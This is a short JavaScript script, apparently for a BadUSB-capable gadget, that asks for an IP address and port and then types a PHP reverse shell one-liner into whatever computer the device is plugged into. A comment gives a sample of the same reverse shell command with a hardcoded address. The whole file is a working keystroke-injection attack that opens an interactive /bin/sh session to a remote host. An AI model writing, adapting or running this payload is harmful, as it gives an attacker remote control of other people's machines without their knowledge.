var dialog = require("dialog");
var badusb = require("badusb");

var ip = dialog.prompt("",15,"IP:")
var port = dialog.prompt("",5,"Port:");
if (ip && port) {
    dialog.info("Connecting to " + ip + ":" + port);
    console.log("Connecting to " + ip + ":" + port);
}

//PHP reverse shell command
//php -r '$ip="10.0.0.25";$port=8080;$sock=fsockopen($ip,$port);exec("/bin/sh -i <&3 >&3 2>&3");'
var cmd = "php -r '$ip=\"" + ip + "\";$port=" + port + ";$sock=fsockopen($ip,$port);exec(\"/bin/sh -i <&3 >&3 2>&3\");'";

if (badusb.setup()) {
    badusb.println(cmd);
    console.log("BadUSB mode enabled");
} else {
    dialog.info("BadUSB not available");
    console.log("BadUSB not available");
}